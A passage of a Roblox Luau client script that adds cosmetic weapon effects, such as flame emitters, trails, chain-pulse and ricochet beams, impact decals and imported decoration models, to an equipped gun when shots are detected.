	table.insert(activeCustomEffects, starPart)

	local starDecal = Instance.new("Decal")
	starDecal.Name = "FrostbiteStar64Front"
	starDecal.Texture = FROSTBITE_CONFIG.Star64Texture
	starDecal.Color3 = Color3.fromRGB(195, 250, 255)
	starDecal.Face = Enum.NormalId.Front
	starDecal.Parent = starPart

	local starWeld = Instance.new("Weld")
	starWeld.Part0 = part
	starWeld.Part1 = starPart
	starWeld.C0 = CFrame.new(0, 0, -(part.Size.Z * 0.5 + 0.35))
	starWeld.Parent = starPart

	local baseSize = starPart.Size
	local baseC0 = starWeld.C0
	local elapsed = 0
	local fadeAcc = 0
	local fadeToggle = false

	local hbConn = RunService.Heartbeat:Connect(function(dt)
		if not part or not part.Parent or not customizerEnabled or currentStyle ~= "Frostbite" then
			snowAlive = false
			return
		end
		elapsed += dt
		fadeAcc += dt

		if fadeAcc >= FROSTBITE_CONFIG.AuroraFadeInterval then
			fadeAcc = 0
			fadeToggle = not fadeToggle
			if auroraTrail and auroraTrail.Parent then
				auroraTrail.Transparency = NumberSequence.new(fadeToggle and 0.85 or 0.15)
			end
		end

		if starPart and starPart.Parent and starWeld and starWeld.Parent then
			local zoomScale = 1 + math.sin(elapsed * FROSTBITE_CONFIG.Star64ZoomSpeed) * FROSTBITE_CONFIG.Star64ZoomAmplitude
			starPart.Size = baseSize * zoomScale
			local rotAngle = math.rad(elapsed * FROSTBITE_CONFIG.Star64RotationSpeed)
			starWeld.C0 = baseC0 * CFrame.Angles(0, 0, rotAngle)
		end
	end)
	table.insert(frostbiteRuntimeConns, hbConn)
end

local function loadDecorationTemplate(modelId)
	if decorationModelCache[modelId] then
		return decorationModelCache[modelId]
	end

	local loadedTemplate
	pcall(function()
		local objects = game:GetObjects(modelId)
		if objects and #objects > 0 then
			local wrapper = Instance.new("Model")
			wrapper.Name = "ScopeDecorationTemplate"
			for _, item in ipairs(objects) do
				item.Parent = wrapper
			end
			loadedTemplate = wrapper
		end
	end)

	if loadedTemplate then
		decorationModelCache[modelId] = loadedTemplate
	end
	return loadedTemplate
end

local function attachDecorationModelToPart(targetPart, styleName)
	local specialCfg = SPECIAL_SCOPE_CONFIGS[styleName]
	if not specialCfg or not specialCfg.DecorationModelId or not targetPart or not targetPart:IsA("BasePart") then
		return
	end
	if targetPart.Parent and targetPart.Parent:FindFirstChildOfClass("Humanoid") then
		return
	end

	local decoName = "ScopeCustomDecoration_" .. styleName
	if targetPart:FindFirstChild(decoName) then
		return
	end

	local template = loadDecorationTemplate(specialCfg.DecorationModelId)
	if not template then
		return
	end

	local decoClone = template:Clone()
	decoClone.Name = decoName

	local parts = {}
	for _, desc in ipairs(decoClone:GetDescendants()) do
		if desc:IsA("LuaSourceContainer") or desc:IsA("Sound") then
			desc:Destroy()
		elseif desc:IsA("BasePart") then
			desc.Anchored = false
			desc.CanCollide = false
			desc.CanQuery = false
			desc.CanTouch = false
			desc.Massless = true
			table.insert(parts, desc)
		end
	end

	if #parts == 0 then
		decoClone:Destroy()
		return
	end

	local decoScale = specialCfg.DecorationScale or 1
	if decoScale ~= 1 then
		pcall(function()
			decoClone:ScaleTo(decoScale)
		end)
		for _, part in ipairs(parts) do
			for _, mesh in ipairs(part:GetDescendants()) do
				if mesh:IsA("SpecialMesh") then
					pcall(function()
						mesh.Scale = mesh.Scale * decoScale
					end)
				end
			end
		end
	end

	decoClone.Parent = targetPart
	table.insert(activeCustomEffects, decoClone)

	local cf = decoClone:GetBoundingBox()
	local centerOffset = cf.Position
	local positionOffset = specialCfg.DecorationOffset or Vector3.zero
	local rootPart = decoClone.PrimaryPart or parts[1]

	for _, part in ipairs(parts) do
		local relPos = (part.Position - centerOffset) + positionOffset
		part.CFrame = targetPart.CFrame * CFrame.new(relPos) * (part.CFrame - part.CFrame.Position)

		local weld = Instance.new("WeldConstraint")
		weld.Part0 = targetPart
		weld.Part1 = part
		weld.Parent = part
	end

	if rootPart and rootPart:IsA("BasePart") then
		decoClone.PrimaryPart = rootPart
	end
end

local function createWeaponFlameEmitter(name, parentAttachment, colorSeq, textureAsset, rateVal)
	local flame = Instance.new("ParticleEmitter")
	flame.Name = name
	flame.Texture = textureAsset or "rbxassetid://11534281007"
	flame.LightEmission = 1
	flame.LightInfluence = 0
	flame.LockedToPart = true
	flame.Color = colorSeq
	flame.Size = NumberSequence.new({
		NumberSequenceKeypoint.new(0.00, 0.32),
		NumberSequenceKeypoint.new(0.45, 0.52),
		NumberSequenceKeypoint.new(1.00, 0.06)
	})
	flame.Transparency = NumberSequence.new({
		NumberSequenceKeypoint.new(0.00, 0.00),
		NumberSequenceKeypoint.new(0.70, 0.15),
		NumberSequenceKeypoint.new(1.00, 1.00)
	})
	flame.Lifetime = NumberRange.new(0.28, 0.48)
	flame.Rate = rateVal or 100
	flame.Speed = NumberRange.new(1.0, 2.0)
	flame.SpreadAngle = Vector2.new(22, 22)
	flame.Acceleration = Vector3.new(0, 4.2, 0)
	flame.RotSpeed = NumberRange.new(-120, 120)
	flame.Rotation = NumberRange.new(0, 360)
	flame.Parent = parentAttachment
	table.insert(activeCustomEffects, flame)
	return flame
end

local function applyWeaponEffectsToPart(part, styleName)
	if not part or not part:IsA("BasePart") then return end
	if part.Parent and part.Parent:FindFirstChildOfClass("Humanoid") then return end

	local flameSeq, _ = getScopeEffectPalette(styleName)
	local isOblivion = (styleName == "OblivionScope")
	local fireTex = isOblivion and OBLIVION_CONFIG.FireTexture or "rbxassetid://241594419"
	local fireRate = isOblivion and 100 or 95

	local lowerY = -(part.Size.Y * 0.15)
	local centerX = 0

	local effect1Z = -(part.Size.Z * 0.35)
	local effect2X = centerX + 0.14
	local effect2Z = part.Size.Z * 0.12
	local trailZ = part.Size.Z * 0.25

	local backAtt1 = part:FindFirstChild("ScopeWeaponBackAtt1")
	if not backAtt1 then
		backAtt1 = Instance.new("Attachment")
		backAtt1.Name = "ScopeWeaponBackAtt1"
		backAtt1.Position = Vector3.new(centerX, lowerY, effect1Z)
		backAtt1.Parent = part
		table.insert(activeCustomEffects, backAtt1)
		createWeaponFlameEmitter("ScopeWeaponBackFlame1", backAtt1, flameSeq, fireTex, fireRate)
	end

	local backAtt2 = part:FindFirstChild("ScopeWeaponBackAtt2")
	if not backAtt2 then
		backAtt2 = Instance.new("Attachment")
		backAtt2.Name = "ScopeWeaponBackAtt2"
		backAtt2.Position = Vector3.new(effect2X, lowerY, effect2Z)
		backAtt2.Parent = part
		table.insert(activeCustomEffects, backAtt2)
		createWeaponFlameEmitter("ScopeWeaponBackFlame2", backAtt2, flameSeq, fireTex, fireRate)
	end

	if isOblivion then
		local sparkAtt = part:FindFirstChild("OblivionSparklesAtt")
		if not sparkAtt then
			sparkAtt = Instance.new("Attachment")
			sparkAtt.Name = "OblivionSparklesAtt"
			sparkAtt.Position = Vector3.new(effect2X, lowerY + 0.10, effect2Z)
			sparkAtt.Parent = part
			table.insert(activeCustomEffects, sparkAtt)
			createWeaponFlameEmitter("fire_sparkles", sparkAtt, OBLIVION_CONFIG.SparklesColor, OBLIVION_CONFIG.SparklesTexture, 7)
		end
	end

	local tAtt0 = part:FindFirstChild("ScopeWeaponTrail0")
	local tAtt1 = part:FindFirstChild("ScopeWeaponTrail1")
	local weaponTrail = part:FindFirstChild("ScopeWeaponTrail")

	if not tAtt0 then
		tAtt0 = Instance.new("Attachment")
		tAtt0.Name = "ScopeWeaponTrail0"
		tAtt0.Position = Vector3.new(centerX, lowerY + 0.27, trailZ)
		tAtt0.Parent = part
		table.insert(activeCustomEffects, tAtt0)
	end

	if not tAtt1 then
		tAtt1 = Instance.new("Attachment")
		tAtt1.Name = "ScopeWeaponTrail1"
		tAtt1.Position = Vector3.new(centerX, lowerY - 0.03, trailZ)
		tAtt1.Parent = part
		table.insert(activeCustomEffects, tAtt1)
	end

	if not weaponTrail then
		weaponTrail = Instance.new("Trail")
		weaponTrail.Name = isOblivion and "Traileelawlaw" or "ScopeWeaponTrail"
		weaponTrail.Attachment0 = tAtt0
		weaponTrail.Attachment1 = tAtt1
		weaponTrail.LightEmission = 1
		weaponTrail.LightInfluence = 0
		weaponTrail.FaceCamera = true
		weaponTrail.Color = isOblivion and OBLIVION_CONFIG.TrailColor or ORIGINAL_TRAIL_COLOR
		weaponTrail.WidthScale = NumberSequence.new({
			NumberSequenceKeypoint.new(0.00, 1.00),
			NumberSequenceKeypoint.new(1.00, 0.00)
		})
		weaponTrail.Transparency = NumberSequence.new({
			NumberSequenceKeypoint.new(0.00, 0.00),
			NumberSequenceKeypoint.new(0.65, 0.15),
			NumberSequenceKeypoint.new(1.00, 1.00)
		})
		weaponTrail.Lifetime = isOblivion and 0.15 or 0.30
		weaponTrail.MinLength = isOblivion and 0.08 or 0.01
		weaponTrail.Parent = part
		table.insert(activeCustomEffects, weaponTrail)
	end
end

--========================================================
-- CUTE SHOT EXPLOSION, CHAIN PULSE TRAIL & PERSISTENT IMPACT EFFECT
--========================================================

local function getEquippedGunMuzzleCFrame()
	local char = player.Character
	if not char then return nil end

	for _, child in ipairs(char:GetChildren()) do
		if child:IsA("Tool") and string.find(string.lower(child.Name), string.lower(GUN_NAME), 1, true) then
			local att = child:FindFirstChild("Muzzle", true)
				or child:FindFirstChild("FirePoint", true)
				or child:FindFirstChild("Barrel", true)
				or child:FindFirstChild("Tip", true)

			if att then
				if att:IsA("Attachment") then
					return att.WorldCFrame
				elseif att:IsA("BasePart") then
					return att.CFrame
				end
			end

			local handle = child:FindFirstChild("Handle") or child:FindFirstChild("Handler") or child:FindFirstChildWhichIsA("BasePart")
			if handle and handle:IsA("BasePart") then
				return handle.CFrame * CFrame.new(-(handle.Size.X * 0.75), -(handle.Size.Y * 0.65), -(handle.Size.Z * 0.5 + 1.35))
			end
		end
	end

	return nil
end

local function attachChampulseBarrelTrail(part, styleName)
	if not part or not part:IsA("BasePart") then return end
	if part.Parent and part.Parent:FindFirstChildOfClass("Humanoid") then return end

	local beamSeq = getChainPulseBeamSequence(styleName or currentStyle)
	local barrelX = -(part.Size.X * 0.75)
	local barrelY = part.Size.Y * 0.55
	local barrelZ = -(part.Size.Z * 0.5 + 1.35)

	local att0 = part:FindFirstChild("ChampulseBarrelTrailAtt0")
	if not att0 then
		att0 = Instance.new("Attachment")
		att0.Name = "ChampulseBarrelTrailAtt0"
		att0.Parent = part
		table.insert(activeCustomEffects, att0)
	end
	att0.Position = Vector3.new(barrelX, barrelY + 0.22, barrelZ)

	local att1 = part:FindFirstChild("ChampulseBarrelTrailAtt1")
	if not att1 then
		att1 = Instance.new("Attachment")
		att1.Name = "ChampulseBarrelTrailAtt1"
		att1.Parent = part
		table.insert(activeCustomEffects, att1)
	end
	att1.Position = Vector3.new(barrelX, barrelY - 0.08, barrelZ)

	local barrelTrail = part:FindFirstChild("ChampulseBarrelTrail")
	if not barrelTrail then
		barrelTrail = Instance.new("Trail")
		barrelTrail.Name = "ChampulseBarrelTrail"
		barrelTrail.Attachment0 = att0
		barrelTrail.Attachment1 = att1
		barrelTrail.Color = beamSeq
		barrelTrail.LightEmission = 1
		barrelTrail.LightInfluence = 0
		barrelTrail.FaceCamera = true
		barrelTrail.WidthScale = NumberSequence.new({
			NumberSequenceKeypoint.new(0.00, 0.90),
			NumberSequenceKeypoint.new(1.00, 0.00)
		})
		barrelTrail.Transparency = NumberSequence.new({
			NumberSequenceKeypoint.new(0.00, 0.00),
			NumberSequenceKeypoint.new(0.75, 0.25),
			NumberSequenceKeypoint.new(1.00, 1.00)
		})
		barrelTrail.Lifetime = 0.24
		barrelTrail.MinLength = 0.01
		barrelTrail.Parent = part
		table.insert(activeCustomEffects, barrelTrail)
	else
		barrelTrail.Color = beamSeq
	end
end

local function spawnChampulseBarrelShotTrail(origin, dir, rayParams, styleName)
	local muzzleCF = getEquippedGunMuzzleCFrame()
	if not muzzleCF then return end

	local beamSeq = getChainPulseBeamSequence(styleName or currentStyle)
	local folder = workspace:FindFirstChild("OblivionRicochetFX")
	if not folder then
		folder = Instance.new("Folder")
		folder.Name = "OblivionRicochetFX"
		folder.Parent = workspace
	end

	local hit = workspace:Raycast(origin, dir * 160, rayParams)
	local startPos = muzzleCF.Position
	local endPos = hit and hit.Position or (startPos + dir * 95)
	local dist = math.max((endPos - startPos).Magnitude, 1)
	local duration = math.clamp(dist / 280, 0.04, 0.14)

	local mover = Instance.new("Part")
	mover.Name = "ChampulseBarrelTrailMover"
	mover.Anchored = true
	mover.CanCollide = false
	mover.CanQuery = false
	mover.CanTouch = false
	mover.Transparency = 1
	mover.Size = Vector3.new(0.1, 0.1, 0.1)
	mover.CFrame = CFrame.new(startPos, endPos)
	mover.Parent = folder

	local a0 = Instance.new("Attachment")
	a0.Position = Vector3.new(0, 0.10, 0)
	a0.Parent = mover

	local a1 = Instance.new("Attachment")
	a1.Position = Vector3.new(0, -0.10, 0)
	a1.Parent = mover

	local trail = Instance.new("Trail")
	trail.Name = "ChampulseBarrelShotTrail"
	trail.Attachment0 = a0
	trail.Attachment1 = a1
	trail.Color = beamSeq
	trail.LightEmission = 1
	trail.LightInfluence = 0
	trail.FaceCamera = true
	trail.WidthScale = NumberSequence.new({
		NumberSequenceKeypoint.new(0.00, 0.95),
		NumberSequenceKeypoint.new(1.00, 0.00)
	})
	trail.Transparency = NumberSequence.new({
		NumberSequenceKeypoint.new(0.00, 0.00),
		NumberSequenceKeypoint.new(0.80, 0.30),
		NumberSequenceKeypoint.new(1.00, 1.00)
	})
	trail.Lifetime = 0.18
	trail.MinLength = 0.01
	trail.Parent = mover

	Debris:AddItem(mover, duration + 0.25)

	local tween = TweenService:Create(
		mover,
		TweenInfo.new(duration, Enum.EasingStyle.Linear, Enum.EasingDirection.Out),
		{CFrame = CFrame.new(endPos, endPos + dir)}
	)
	tween:Play()
end

local function spawnCuteShotExplosion(styleName)
	local specialCfg = SPECIAL_SCOPE_CONFIGS[styleName]
	if not specialCfg or not specialCfg.BeamTexture then
		return
	end

	local muzzleCF = getEquippedGunMuzzleCFrame()
	if not muzzleCF then
		return
	end

	local burstPart = Instance.new("Part")
	burstPart.Name = "CuteShotBurstFX"
	burstPart.Anchored = true
	burstPart.CanCollide = false
	burstPart.CanQuery = false
	burstPart.CanTouch = false
	burstPart.Transparency = 1
	burstPart.Size = Vector3.new(0.1, 0.1, 0.1)
	burstPart.CFrame = muzzleCF
	burstPart.Parent = workspace

	local att = Instance.new("Attachment")
	att.Parent = burstPart

	local emitter = Instance.new("ParticleEmitter")
	emitter.Name = "CuteShotTextureBurst"
	emitter.Texture = specialCfg.BeamTexture
	emitter.Color = ColorSequence.new(WHITE)
	emitter.LightEmission = 0.85
	emitter.LightInfluence = 0.1
	emitter.Brightness = 2.0
	emitter.Size = NumberSequence.new({
		NumberSequenceKeypoint.new(0.00, 0.15),
		NumberSequenceKeypoint.new(0.28, 0.72),
		NumberSequenceKeypoint.new(0.75, 0.55),
		NumberSequenceKeypoint.new(1.00, 0.00)
	})
	emitter.Transparency = NumberSequence.new({
		NumberSequenceKeypoint.new(0.00, 0.00),
		NumberSequenceKeypoint.new(0.65, 0.10),
		NumberSequenceKeypoint.new(1.00, 1.00)
	})
	emitter.Lifetime = NumberRange.new(0.32, 0.52)
	emitter.Speed = NumberRange.new(3.5, 8.5)
	emitter.SpreadAngle = Vector2.new(180, 180)
	emitter.Drag = 4.5
	emitter.Acceleration = Vector3.new(0, 2.5, 0)
	emitter.RotSpeed = NumberRange.new(-160, 160)
	emitter.Rotation = NumberRange.new(0, 360)
	emitter.Rate = 0
	emitter.Parent = att

	emitter:Emit(16)
	Debris:AddItem(burstPart, 0.75)
end

local function buildRicochetFilter()
	local rayParams = RaycastParams.new()
	rayParams.FilterType = Enum.RaycastFilterType.Exclude
	local ignoreList = {}
	if player.Character then
		table.insert(ignoreList, player.Character)
	end
	local fxFolder = workspace:FindFirstChild("OblivionRicochetFX")
	if fxFolder then
		table.insert(ignoreList, fxFolder)
	end
	local impactFolder = workspace:FindFirstChild("ScopePersistentImpactFX")
	if impactFolder then
		table.insert(ignoreList, impactFolder)
	end
	rayParams.FilterDescendantsInstances = ignoreList
	return rayParams
end

local function getShotOriginAndDirection()
	local cam = workspace.CurrentCamera
	if not cam then
		return nil, nil
	end

	local mouseLoc = UIS:GetMouseLocation()
	local ray = cam:ViewportPointToRay(mouseLoc.X, mouseLoc.Y)
	return ray.Origin, ray.Direction.Unit
end

local function spawnPersistentSurfaceImpactEffect(styleName, hitPosition, hitNormal)
	local specialCfg = SPECIAL_SCOPE_CONFIGS[styleName]
	if not specialCfg or not specialCfg.ImpactTexture then
		return
	end

	local folder = workspace:FindFirstChild("ScopePersistentImpactFX")
	if not folder then
		folder = Instance.new("Folder")
		folder.Name = "ScopePersistentImpactFX"
		folder.Parent = workspace
	end

	local normal = (hitNormal and hitNormal.Magnitude > 0) and hitNormal.Unit or Vector3.yAxis
	local placePos = hitPosition + normal * 0.04
	local lookCF = CFrame.lookAt(placePos, placePos + normal)

	local impactPart = Instance.new("Part")
	impactPart.Name = "ScopeImpactSpot_" .. styleName
	impactPart.Anchored = true
	impactPart.CanCollide = false
	impactPart.CanQuery = false
	impactPart.CanTouch = false
	impactPart.Transparency = 1
	impactPart.Size = Vector3.new(0.2, 0.2, 0.2)
	impactPart.CFrame = lookCF
	impactPart.Parent = folder

	local att = Instance.new("Attachment")
	att.Parent = impactPart

	local emitter = Instance.new("ParticleEmitter")
	emitter.Name = "ScopePersistentImpactEmitter"
	emitter.Texture = specialCfg.ImpactTexture
	emitter.Color = ColorSequence.new(WHITE)
	emitter.LightEmission = 0.85
	emitter.LightInfluence = 0.1
	emitter.Brightness = 2.0
	emitter.LockedToPart = true
	emitter.Size = NumberSequence.new({
		NumberSequenceKeypoint.new(0.00, 0.25),
		NumberSequenceKeypoint.new(0.20, 1.35),
		NumberSequenceKeypoint.new(1.00, 1.15)
	})
	emitter.Transparency = NumberSequence.new({
		NumberSequenceKeypoint.new(0.00, 0.00),
		NumberSequenceKeypoint.new(0.85, 0.00),
		NumberSequenceKeypoint.new(1.00, 0.00)
	})
	emitter.Lifetime = NumberRange.new(120, 120)
	emitter.Speed = NumberRange.new(0.01, 0.05)
	emitter.SpreadAngle = Vector2.new(12, 12)
	emitter.RotSpeed = NumberRange.new(-25, 25)
	emitter.Rotation = NumberRange.new(0, 360)
	emitter.Rate = 2
	emitter.Parent = att
	emitter:Emit(2)

	local billboard = Instance.new("BillboardGui")
	billboard.Name = "ScopePersistentImpactBillboard"
	billboard.Size = UDim2.fromOffset(64, 64)
	billboard.StudsOffset = Vector3.zero
	billboard.AlwaysOnTop = false
	billboard.MaxDistance = 160
	billboard.Adornee = impactPart
	billboard.Parent = impactPart

	local img = Instance.new("ImageLabel")
	img.Size = UDim2.fromScale(1, 1)
	img.BackgroundTransparency = 1
	img.Image = specialCfg.ImpactTexture
	img.ImageColor3 = WHITE
	img.ScaleType = Enum.ScaleType.Fit
	img.Parent = billboard
end

local function spawnCrossedSeparatedChainPulseBeams(origin, dir, rayParams, styleName)
	local folder = workspace:FindFirstChild("OblivionRicochetFX")
	if not folder then
		folder = Instance.new("Folder")
		folder.Name = "OblivionRicochetFX"
		folder.Parent = workspace
	end

	local beamSeq = getChainPulseBeamSequence(styleName or currentStyle)
	local muzzleCF = getEquippedGunMuzzleCFrame()
	local startPos = muzzleCF and muzzleCF.Position or origin
	local mainHit = workspace:Raycast(origin, dir * 180, rayParams)
	local targetPos = mainHit and mainHit.Position or (origin + dir * 120)

	local function createSingleSeparateBeam(posA, posB, width, curve0, curve1)
		local partA = Instance.new("Part")
		partA.Name = "ChampulseSepA"
		partA.Anchored = true
		partA.CanCollide = false
		partA.CanQuery = false
		partA.CanTouch = false
		partA.Transparency = 1
		partA.Size = Vector3.new(0.1, 0.1, 0.1)
		partA.CFrame = CFrame.new(posA)
		partA.Parent = folder

		local partB = Instance.new("Part")
		partB.Name = "ChampulseSepB"
		partB.Anchored = true
		partB.CanCollide = false
		partB.CanQuery = false
		partB.CanTouch = false
		partB.Transparency = 1
		partB.Size = Vector3.new(0.1, 0.1, 0.1)
		partB.CFrame = CFrame.new(posB)
		partB.Parent = folder

		local attA = Instance.new("Attachment")
		attA.Parent = partA

		local attB = Instance.new("Attachment")
		attB.Parent = partB

		local beam = Instance.new("Beam")
		beam.Name = "OblivionRicochetBeam"
		beam.Attachment0 = attA
		beam.Attachment1 = attB
		beam.Color = beamSeq
		beam.Width0 = width
		beam.Width1 = width * 0.8
		beam.CurveSize0 = curve0 or 0
		beam.CurveSize1 = curve1 or 0
		beam.LightEmission = 1
		beam.LightInfluence = 0
		beam.Brightness = 3.2
		beam.FaceCamera = true
		beam.Enabled = true
		beam.Transparency = NumberSequence.new({
			NumberSequenceKeypoint.new(0, 0),
			NumberSequenceKeypoint.new(0.75, 0.25),
			NumberSequenceKeypoint.new(1, 1)
		})
		beam.Parent = partA

		Debris:AddItem(partA, 0.28)
		Debris:AddItem(partB, 0.28)
	end

	local beamCount = 16
	for i = 1, beamCount do
		local fracStart = ((i - 1) % 4) * 0.2
		local fracEnd = math.clamp(fracStart + 0.35 + ((i % 3) * 0.15), 0.2, 1.0)

		local baseStart = startPos:Lerp(targetPos, fracStart)
		local baseEnd = startPos:Lerp(targetPos, fracEnd)

		local angleA = i * 1.95
		local angleB = i * 3.15 + 1.1
		local radA = 1.1 + (i % 4) * 0.95
		local radB = 1.4 + ((i + 1) % 4) * 1.15

		local p1 = baseStart + Vector3.new(
			math.cos(angleA) * radA,
			math.sin(angleA * 1.3) * (radA * 0.8),
			math.sin(angleA) * radA
		)
		local p2 = baseEnd + Vector3.new(
			math.cos(angleB) * radB,
			math.sin(angleB * 1.2) * (radB * 0.8),
			math.sin(angleB) * radB
		)

		local c0 = ((i % 2 == 0) and 1 or -1) * (0.4 + (i % 3) * 0.45)
		local c1 = ((i % 3 == 0) and -1 or 1) * (0.4 + ((i + 1) % 3) * 0.45)

		createSingleSeparateBeam(p1, p2, 0.38 + (i % 3) * 0.08, c0, c1)
	end
end

local function animateSingleRicochetStep(generation, startPos, incomingDir, impactNormal, width, stepIndex, maxSteps, rayParams, onDone)
	if generation ~= activeRicochetGeneration or not customizerEnabled then
		return
	end
	if stepIndex > maxSteps then
		if onDone then onDone() end
		return
	end

	local folder = workspace:FindFirstChild("OblivionRicochetFX")
	if not folder then
		folder = Instance.new("Folder")
		folder.Name = "OblivionRicochetFX"
		folder.Parent = workspace
	end

	local specialCfg = SPECIAL_SCOPE_CONFIGS[currentStyle]
	local _, beamColor = getScopeEffectPalette(currentStyle)
	local isOblivion = (currentStyle == "OblivionScope")

	local normal = impactNormal.Unit
	local bounceDir = (incomingDir - 2 * incomingDir:Dot(normal) * normal).Unit
	local stepStart = startPos + normal * 0.06

	local hit = workspace:Raycast(stepStart, bounceDir * 110, rayParams)
	local stepEnd = hit and hit.Position or (stepStart + bounceDir * 110)
	local dist = math.max((stepEnd - stepStart).Magnitude, 0.5)
	local travelTime = math.clamp(dist / 260, 0.04, 0.16)

	local p0 = Instance.new("Part")
	p0.Name = "RicochetStart"
	p0.Anchored = true
	p0.CanCollide = false
	p0.CanQuery = false
	p0.CanTouch = false
	p0.Transparency = 1
	p0.Size = Vector3.new(0.1, 0.1, 0.1)
	p0.CFrame = CFrame.new(stepStart)
	p0.Parent = folder

	local p1 = Instance.new("Part")
	p1.Name = "RicochetHead"
	p1.Anchored = true
	p1.CanCollide = false
	p1.CanQuery = false
	p1.CanTouch = false
	p1.Transparency = 1
	p1.Size = Vector3.new(0.1, 0.1, 0.1)
	p1.CFrame = CFrame.new(stepStart)
	p1.Parent = folder

	local a0 = Instance.new("Attachment")
	a0.Parent = p0

	local a1 = Instance.new("Attachment")
	a1.Parent = p1

	local beam = Instance.new("Beam")
	beam.Name = isOblivion and "CustomBeam" or "OblivionRicochetBeam"
	beam.Attachment0 = a0
	beam.Attachment1 = a1
	beam.Color = beamColor
	if specialCfg and specialCfg.BeamTexture then
		beam.Texture = specialCfg.BeamTexture
		beam.TextureMode = Enum.TextureMode.Stretch
		beam.TextureLength = 1
		beam.TextureSpeed = 0
	elseif isOblivion then
		beam.TextureMode = OBLIVION_CONFIG.Beam.TextureMode
		beam.TextureLength = OBLIVION_CONFIG.Beam.TextureLength
		beam.TextureSpeed = OBLIVION_CONFIG.Beam.TextureSpeed
		beam.Segments = OBLIVION_CONFIG.Beam.Segments
		beam.FaceCamera = OBLIVION_CONFIG.Beam.FaceCamera
	end
	beam.Width0 = isOblivion and OBLIVION_CONFIG.Beam.Width0 or width
	beam.Width1 = isOblivion and OBLIVION_CONFIG.Beam.Width1 or (width * 0.85)
	beam.LightEmission = isOblivion and OBLIVION_CONFIG.Beam.LightEmission or 1
	beam.LightInfluence = isOblivion and OBLIVION_CONFIG.Beam.LightInfluence or 0
	beam.Brightness = 3.5
	beam.Enabled = true
	beam.Transparency = NumberSequence.new({
		NumberSequenceKeypoint.new(0, 0),
		NumberSequenceKeypoint.new(1, 0)
	})
	beam.Parent = p0

	Debris:AddItem(p0, travelTime + 0.25)
	Debris:AddItem(p1, travelTime + 0.25)

	local tween = TweenService:Create(
		p1,
		TweenInfo.new(travelTime, Enum.EasingStyle.Linear, Enum.EasingDirection.Out),
		{CFrame = CFrame.new(stepEnd)}
	)
	tween:Play()

	tween.Completed:Connect(function()
		if generation ~= activeRicochetGeneration then
			if p0 and p0.Parent then p0:Destroy() end
			if p1 and p1.Parent then p1:Destroy() end
			return
		end

		if hit and hit.Instance and hit.Instance.CanCollide and stepIndex < maxSteps then
			animateSingleRicochetStep(
				generation,
				hit.Position,
				bounceDir,
				hit.Normal,
				math.max(width * 0.85, 0.35),
				stepIndex + 1,
				maxSteps,
				rayParams,
				function()
					task.delay(0.12, function()
						if p0 and p0.Parent then p0:Destroy() end
						if p1 and p1.Parent then p1:Destroy() end
					end)
				end
			)
		else
			task.delay(0.16, function()
				if p0 and p0.Parent then p0:Destroy() end
				if p1 and p1.Parent then p1:Destroy() end
				if onDone then onDone() end
			end)
		end
	end)
end

local function watchPostShotImpactAndRicochet(styleName)
	local origin, dir = getShotOriginAndDirection()
	if not origin or not dir then
		return
	end

	local rayParams = buildRicochetFilter()
	local hit = workspace:Raycast(origin, dir * 220, rayParams)
	if not hit or not hit.Instance then
		return
	end

	local distanceToHit = (hit.Position - origin).Magnitude
	local flightDelay = math.clamp(distanceToHit / 240, 0.03, 0.32)

	if hasImpactDecalEnabled(styleName) then
		task.delay(flightDelay, function()
			if not customizerEnabled or currentStyle ~= styleName then
				return
			end
			spawnPersistentSurfaceImpactEffect(styleName, hit.Position, hit.Normal)
		end)
	end

	if hasRicochetEnabled(styleName) and hit.Instance.CanCollide then
		activeRicochetGeneration += 1
		local myGeneration = activeRicochetGeneration
		clearActiveRicochetFolder()

		task.delay(flightDelay, function()
			if myGeneration ~= activeRicochetGeneration or not customizerEnabled then
				return
			end
			animateSingleRicochetStep(myGeneration, hit.Position, dir, hit.Normal, 0.75, 1, 5, rayParams)
		end)
	end
end

local function hasEquippedGun()
	local char = player.Character
	if not char then
		return false
	end
	for _, child in ipairs(char:GetChildren()) do
		if child:IsA("Tool") and string.find(string.lower(child.Name), string.lower(GUN_NAME), 1, true) then
			return true
		end
	end
	return false
end

onRealShotFired = function()
	if not customizerEnabled then
		return
	end
	if not hasEquippedGun() then
		return
	end

	local now = os.clock()
	if now - lastEquippedClock < 0.35 then
		return
	end
	if now - lastShotTriggerClock < 0.14 then
		return
	end
	lastShotTriggerClock = now

	if isChainPulseStyle(currentStyle) then
		local pulseStyle = currentStyle
		champulseShotCounter += 1
		local isSecondShotSpecial = (champulseShotCounter % 2 == 0)

		local origin, dir = getShotOriginAndDirection()
		if origin and dir then
			local rayParams = buildRicochetFilter()
			spawnChampulseBarrelShotTrail(origin, dir, rayParams, pulseStyle)

			if not isSecondShotSpecial then
				spawnCrossedSeparatedChainPulseBeams(origin, dir, rayParams, pulseStyle)
			else
				spawnCrossedSeparatedChainPulseBeams(origin, dir, rayParams, pulseStyle)
				local hit = workspace:Raycast(origin, dir * 180, rayParams)
				if hit and hit.Instance and hit.Instance.CanCollide then
					activeRicochetGeneration += 1
					local myGeneration = activeRicochetGeneration
					local distanceToHit = (hit.Position - origin).Magnitude
					local flightDelay = math.clamp(distanceToHit / 240, 0.03, 0.32)

					task.delay(flightDelay, function()
						if myGeneration ~= activeRicochetGeneration or not customizerEnabled or not isChainPulseStyle(currentStyle) then
							return
						end
						animateSingleRicochetStep(myGeneration, hit.Position, dir, hit.Normal, 0.75, 1, 5, rayParams)
					end)
				end
			end
		end
		return
	end

	local wantsRicochet = hasRicochetEnabled(currentStyle)
	local wantsBurst = hasCuteShotBurstEnabled(currentStyle)
	local wantsImpact = hasImpactDecalEnabled(currentStyle)
	if not wantsRicochet and not wantsBurst and not wantsImpact then
		return
	end

	if wantsBurst then
		spawnCuteShotExplosion(currentStyle)
	end

	if wantsRicochet or wantsImpact then
		watchPostShotImpactAndRicochet(currentStyle)
	end
end

if not shotWatcherConn then
	shotWatcherConn = workspace.DescendantAdded:Connect(function(obj)
		if not customizerEnabled then
			return
		end

		if obj:IsA("Sound") and getStyleReloadSound(currentStyle) and isReloadSoundObject(obj) then
			applyReloadSoundSwapAndMute(obj)
			return
		end

		if not hasEquippedGun() then
			return
		end
		if not ((hasRicochetEnabled(currentStyle) or hasCuteShotBurstEnabled(currentStyle) or hasImpactDecalEnabled(currentStyle)) or isChainPulseStyle(currentStyle)) then
			return
		end
		if obj:IsA("Beam") and obj.Name ~= "OblivionRicochetBeam" then
			local now = os.clock()
			if now - lastEquippedClock >= 0.35 and now - lastShotTriggerClock >= 0.14 then
				task.defer(onRealShotFired)
			end
		end
	end)
end

UIS.InputBegan:Connect(function(input, gameProcessed)
